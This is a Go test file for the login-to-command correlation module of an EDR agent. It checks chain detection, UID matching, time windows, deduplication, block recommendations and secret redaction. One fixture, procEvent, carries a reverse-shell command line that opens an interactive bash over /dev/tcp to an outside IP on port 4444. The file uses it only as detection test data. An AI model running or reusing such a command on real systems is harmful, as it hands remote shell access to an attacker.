package correlate

import (
	"fmt"
	"io"
	"log/slog"
	"strings"
	"testing"
	"time"

	"github.com/sentineledr/agent/internal/model"
)

// cfgTestSecret is a sentinel planted in a process event's cmdline/evidence. The
// redaction test asserts it never surfaces in a synthesised correlation event —
// proving the chain is built from markers, never by echoing the command line.
const cfgTestSecret = "S3cr3t-P@ssw0rd-do-not-echo-9f3a"

func testLogger() *slog.Logger {
	return slog.New(slog.NewTextHandler(io.Discard, nil))
}

// newTestManager returns a Manager with a controllable clock (returns *cur) and a
// fixed username->uid resolver, so no real /etc/passwd is touched.
func newTestManager(t *testing.T, cfg Config, cur *time.Time, uids map[string]int) *Manager {
	t.Helper()
	m := New(cfg, testLogger())
	m.now = func() time.Time { return *cur }
	m.uidForUser = func(u string) (int, bool) {
		id, ok := uids[u]
		return id, ok
	}
	return m
}

func sshAccepted(ip, user string, seq uint64, ts time.Time) model.Event {
	return model.Event{
		Seq: seq, Type: model.EventSSH, Severity: model.SevInfo, Score: 10,
		Title:     acceptedLoginTitle,
		Message:   fmt.Sprintf("%s logged in from %s via publickey", user, ip),
		TraceKey:  ip,
		Entities:  map[string]string{"ip": ip, "user": user},
		Data:      map[string]any{"method": "publickey", "port": 22},
		Timestamp: ts,
	}
}

// procEvent mirrors the shape internal/collector/process emits: uid as an int in
// Data, user entity as the numeric uid string, cmdline/evidence carrying the raw
// command (here seeded with the sentinel secret).
func procEvent(uid int, attackType, rule string, score int, sev model.Severity, seq uint64, ts time.Time) model.Event {
	return model.Event{
		Seq: seq, Type: model.EventProcess, Severity: sev, Score: score,
		Title:    "reverse shell",
		Message:  "high-risk process",
		TraceKey: "pid-lineage",
		Entities: map[string]string{
			"process": "bash",
			"pid":     "4242",
			"ppid":    "1000",
			"user":    fmt.Sprintf("%d", uid),
		},
		Data: map[string]any{
			"attack_type": attackType,
			"rule":        rule,
			"pid":         4242,
			"uid":         uid,
			"cmdline":     "bash -i >& /dev/tcp/45.9.148.99/4444 " + cfgTestSecret,
			"evidence":    cfgTestSecret,
		},
		Timestamp: ts,
	}
}

func collect() (*[]model.Event, func(model.Event) error) {
	var got []model.Event
	return &got, func(e model.Event) error { got = append(got, e); return nil }
}

func TestChainDetected(t *testing.T) {
	base := time.Date(2026, 8, 6, 3, 0, 0, 0, time.UTC)
	cur := base
	m := newTestManager(t, Config{}, &cur, map[string]int{"root": 0})
	got, emit := collect()

	m.Observe(sshAccepted("45.9.148.99", "root", 1, cur), emit)
	cur = base.Add(30 * time.Second)
	m.Observe(procEvent(0, "reverse_shell", "reverse_shell", 95, model.SevCritical, 2, cur), emit)

	if len(*got) != 1 {
		t.Fatalf("want 1 correlation event, got %d", len(*got))
	}
	e := (*got)[0]
	if e.Type != model.EventCorrelation {
		t.Fatalf("want type %q, got %q", model.EventCorrelation, e.Type)
	}
	if e.TraceKey != "45.9.148.99" {
		t.Fatalf("want TraceKey to be the login IP, got %q", e.TraceKey)
	}
	if e.Severity != model.SevCritical {
		t.Fatalf("want critical severity carried through, got %q", e.Severity)
	}
	if e.Entities["user"] != "root" || e.Entities["uid"] != "0" {
		t.Fatalf("unexpected entities: %+v", e.Entities)
	}
	if e.Data["attack_type"] != "reverse_shell" {
		t.Fatalf("want attack_type reverse_shell, got %v", e.Data["attack_type"])
	}
	if e.Data["seconds_after_login"] != 30 {
		t.Fatalf("want seconds_after_login 30, got %v", e.Data["seconds_after_login"])
	}
}

func TestNoChainDifferentUID(t *testing.T) {
	base := time.Date(2026, 8, 6, 3, 0, 0, 0, time.UTC)
	cur := base
	m := newTestManager(t, Config{}, &cur, map[string]int{"root": 0})
	got, emit := collect()

	m.Observe(sshAccepted("45.9.148.99", "root", 1, cur), emit)
	cur = base.Add(10 * time.Second)
	// www-data (uid 33) web-RCE — a different UID than the root login.
	m.Observe(procEvent(33, "web_rce", "webserver_spawns_shell", 85, model.SevHigh, 2, cur), emit)

	if len(*got) != 0 {
		t.Fatalf("uid mismatch must not chain, got %d events", len(*got))
	}
}

func TestWindowExpiry(t *testing.T) {
	base := time.Date(2026, 8, 6, 3, 0, 0, 0, time.UTC)
	cur := base
	m := newTestManager(t, Config{Window: 5 * time.Minute}, &cur, map[string]int{"root": 0})
	got, emit := collect()

	m.Observe(sshAccepted("45.9.148.99", "root", 1, cur), emit)
	cur = base.Add(6 * time.Minute) // past the 5m window
	m.Observe(procEvent(0, "cryptominer", "miner", 92, model.SevCritical, 2, cur), emit)

	if len(*got) != 0 {
		t.Fatalf("expired login must not chain, got %d events", len(*got))
	}
}

func TestLowScoreIgnored(t *testing.T) {
	base := time.Date(2026, 8, 6, 3, 0, 0, 0, time.UTC)
	cur := base
	m := newTestManager(t, Config{}, &cur, map[string]int{"root": 0})
	got, emit := collect()

	m.Observe(sshAccepted("45.9.148.99", "root", 1, cur), emit)
	cur = base.Add(10 * time.Second)
	// Below the default MinScore (65); must be treated as not-high-risk.
	m.Observe(procEvent(0, "recon", "low_rule", 20, model.SevLow, 2, cur), emit)

	if len(*got) != 0 {
		t.Fatalf("sub-threshold process must not chain, got %d events", len(*got))
	}
}

func TestBruteForceNotTreatedAsLogin(t *testing.T) {
	base := time.Date(2026, 8, 6, 3, 0, 0, 0, time.UTC)
	cur := base
	m := newTestManager(t, Config{}, &cur, map[string]int{"root": 0})
	got, emit := collect()

	// An SSH event that is NOT an accepted login (brute-force alert) must not
	// populate the login window, even though Type==EventSSH.
	brute := sshAccepted("45.9.148.99", "root", 1, cur)
	brute.Title = "SSH brute-force detected"
	m.Observe(brute, emit)

	cur = base.Add(10 * time.Second)
	m.Observe(procEvent(0, "reverse_shell", "reverse_shell", 95, model.SevCritical, 2, cur), emit)

	if len(*got) != 0 {
		t.Fatalf("brute-force must not seed a login window, got %d events", len(*got))
	}
}

func TestDedup(t *testing.T) {
	base := time.Date(2026, 8, 6, 3, 0, 0, 0, time.UTC)
	cur := base
	m := newTestManager(t, Config{}, &cur, map[string]int{"root": 0})
	got, emit := collect()

	m.Observe(sshAccepted("45.9.148.99", "root", 1, cur), emit)
	cur = base.Add(10 * time.Second)
	p := procEvent(0, "reverse_shell", "reverse_shell", 95, model.SevCritical, 2, cur)
	m.Observe(p, emit)
	m.Observe(p, emit) // identical (same ip|pid|rule) -> deduped

	if len(*got) != 1 {
		t.Fatalf("want a single de-duplicated correlation, got %d", len(*got))
	}
}

// TestEmittedPrunedOnCommandPath pins CORR-C1: the dedup table (m.emitted) must
// be reclaimed on the command path, not only when a fresh login arrives.
// observeCommand is the sole writer of m.emitted and it has no size cap, so on a
// host with sparse logins the table would otherwise grow past its 2*Window TTL
// unbounded. Here one chain seeds a key, then — with NO further login — a later
// high-risk command (for an untracked uid, so it inserts nothing itself) must
// still evict the now-expired key.
func TestEmittedPrunedOnCommandPath(t *testing.T) {
	base := time.Date(2026, 8, 6, 3, 0, 0, 0, time.UTC)
	cur := base
	m := newTestManager(t, Config{Window: 5 * time.Minute}, &cur, map[string]int{"root": 0})
	_, emit := collect()

	m.Observe(sshAccepted("45.9.148.99", "root", 1, cur), emit)
	cur = base.Add(10 * time.Second)
	m.Observe(procEvent(0, "reverse_shell", "reverse_shell", 95, model.SevCritical, 2, cur), emit)

	m.mu.Lock()
	n0 := len(m.emitted)
	m.mu.Unlock()
	if n0 != 1 {
		t.Fatalf("want 1 dedup key after the first chain, got %d", n0)
	}

	// Advance well past the dedup TTL (2*Window = 10m) and feed another high-risk
	// command for an UNTRACKED uid (no login), so it reclaims the stale key
	// without inserting a new one.
	cur = base.Add(20 * time.Minute)
	m.Observe(procEvent(1000, "reverse_shell", "reverse_shell", 95, model.SevCritical, 3, cur), emit)

	m.mu.Lock()
	n1 := len(m.emitted)
	m.mu.Unlock()
	if n1 != 0 {
		t.Fatalf("stale dedup key must be reclaimed on the command path, got %d keys", n1)
	}
}

func TestUnresolvableUserNoChain(t *testing.T) {
	base := time.Date(2026, 8, 6, 3, 0, 0, 0, time.UTC)
	cur := base
	// resolver knows no users -> login cannot be keyed by uid.
	m := newTestManager(t, Config{}, &cur, map[string]int{})
	got, emit := collect()

	m.Observe(sshAccepted("45.9.148.99", "ghost", 1, cur), emit)
	cur = base.Add(10 * time.Second)
	m.Observe(procEvent(0, "reverse_shell", "reverse_shell", 95, model.SevCritical, 2, cur), emit)

	if len(*got) != 0 {
		t.Fatalf("unresolvable login user must not chain, got %d events", len(*got))
	}
}

func TestIgnoresOwnCorrelationEvents(t *testing.T) {
	base := time.Date(2026, 8, 6, 3, 0, 0, 0, time.UTC)
	cur := base
	m := newTestManager(t, Config{}, &cur, map[string]int{"root": 0})
	got, emit := collect()

	// Feeding a correlation event back in must be inert (no loop, no panic).
	m.Observe(model.Event{Type: model.EventCorrelation, Score: 99, Title: "Post-login high-risk command"}, emit)
	if len(*got) != 0 {
		t.Fatalf("correlation events must not re-correlate, got %d", len(*got))
	}
}

func TestBlockRecommendationGated(t *testing.T) {
	base := time.Date(2026, 8, 6, 3, 0, 0, 0, time.UTC)

	// Block=false (default): no recommend key even for a critical chain.
	curA := base
	mA := newTestManager(t, Config{}, &curA, map[string]int{"root": 0})
	gotA, emitA := collect()
	mA.Observe(sshAccepted("45.9.148.99", "root", 1, curA), emitA)
	curA = base.Add(5 * time.Second)
	mA.Observe(procEvent(0, "reverse_shell", "reverse_shell", 95, model.SevCritical, 2, curA), emitA)
	if len(*gotA) != 1 {
		t.Fatalf("want 1 event, got %d", len(*gotA))
	}
	if _, ok := (*gotA)[0].Data["recommend"]; ok {
		t.Fatalf("Block=false must not recommend a block")
	}

	// Block=true + critical -> recommend=block_ip.
	curB := base
	mB := newTestManager(t, Config{Block: true}, &curB, map[string]int{"root": 0})
	gotB, emitB := collect()
	mB.Observe(sshAccepted("45.9.148.99", "root", 1, curB), emitB)
	curB = base.Add(5 * time.Second)
	mB.Observe(procEvent(0, "reverse_shell", "reverse_shell", 95, model.SevCritical, 2, curB), emitB)
	if len(*gotB) != 1 {
		t.Fatalf("want 1 event, got %d", len(*gotB))
	}
	if (*gotB)[0].Data["recommend"] != "block_ip" {
		t.Fatalf("Block=true critical chain must recommend block_ip, got %v", (*gotB)[0].Data["recommend"])
	}

	// Block=true but only High severity -> still no auto-block (critical-only).
	curC := base
	mC := newTestManager(t, Config{Block: true}, &curC, map[string]int{"deploy": 1000})
	gotC, emitC := collect()
	mC.Observe(sshAccepted("45.9.148.99", "deploy", 1, curC), emitC)
	curC = base.Add(5 * time.Second)
	mC.Observe(procEvent(1000, "tmp_exec", "tmp_exec", 70, model.SevHigh, 2, curC), emitC)
	if len(*gotC) != 1 {
		t.Fatalf("want 1 event, got %d", len(*gotC))
	}
	if _, ok := (*gotC)[0].Data["recommend"]; ok {
		t.Fatalf("non-critical chain must not auto-block even with Block=true")
	}
}

// TestRedactionNoSecretEcho is the load-bearing security check: a secret riding a
// process cmdline/evidence must never appear in any field of the correlation
// event, because the chain is synthesised from markers, not copied from the
// command line.
func TestRedactionNoSecretEcho(t *testing.T) {
	base := time.Date(2026, 8, 6, 3, 0, 0, 0, time.UTC)
	cur := base
	m := newTestManager(t, Config{}, &cur, map[string]int{"root": 0})
	got, emit := collect()

	m.Observe(sshAccepted("45.9.148.99", "root", 1, cur), emit)
	cur = base.Add(10 * time.Second)
	m.Observe(procEvent(0, "reverse_shell", "reverse_shell", 95, model.SevCritical, 2, cur), emit)

	if len(*got) != 1 {
		t.Fatalf("want 1 event, got %d", len(*got))
	}
	e := (*got)[0]

	// Enumerate every stringly field the event carries.
	fields := []string{e.Title, e.Message, e.TraceKey, string(e.Type), string(e.Severity)}
	for k, v := range e.Entities {
		fields = append(fields, k, v)
	}
	for k, v := range e.Data {
		fields = append(fields, k, str(v))
	}
	for _, f := range fields {
		if strings.Contains(f, cfgTestSecret) {
			t.Fatalf("secret leaked into correlation event field: %q", f)
		}
	}
}

func TestParsePasswd(t *testing.T) {
	content := []byte("root:x:0:0:root:/root:/bin/bash\n" +
		"# comment\n" +
		"deploy:x:1000:1000::/home/deploy:/bin/bash\n" +
		"malformed-line\n" +
		"bad:x:notanumber:0::/:/bin/false\n")
	m := parsePasswd(content)
	if m["root"] != 0 {
		t.Fatalf("want root=0, got %d", m["root"])
	}
	if m["deploy"] != 1000 {
		t.Fatalf("want deploy=1000, got %d", m["deploy"])
	}
	if _, ok := m["bad"]; ok {
		t.Fatalf("non-numeric uid line must be skipped")
	}
	if len(m) != 2 {
		t.Fatalf("want 2 parsed users, got %d", len(m))
	}
}

// TestResolverCaching verifies the resolver re-reads only on mtime change.
func TestResolverCaching(t *testing.T) {
	reads := 0
	r := &passwdResolver{
		path: "/etc/passwd",
		stat: func(string) (int64, error) { return 7, nil }, // constant mtime
		open: func(string) ([]byte, error) {
			reads++
			return []byte("root:x:0:0::/root:/bin/bash\n"), nil
		},
	}
	if uid, ok := r.lookup("root"); !ok || uid != 0 {
		t.Fatalf("first lookup failed: uid=%d ok=%v", uid, ok)
	}
	if _, _ = r.lookup("root"); reads != 1 {
		t.Fatalf("stable mtime must not re-read; reads=%d", reads)
	}
	// mtime changes -> one more read.
	r.stat = func(string) (int64, error) { return 8, nil }
	_, _ = r.lookup("root")
	if reads != 2 {
		t.Fatalf("changed mtime must trigger a re-read; reads=%d", reads)
	}
}
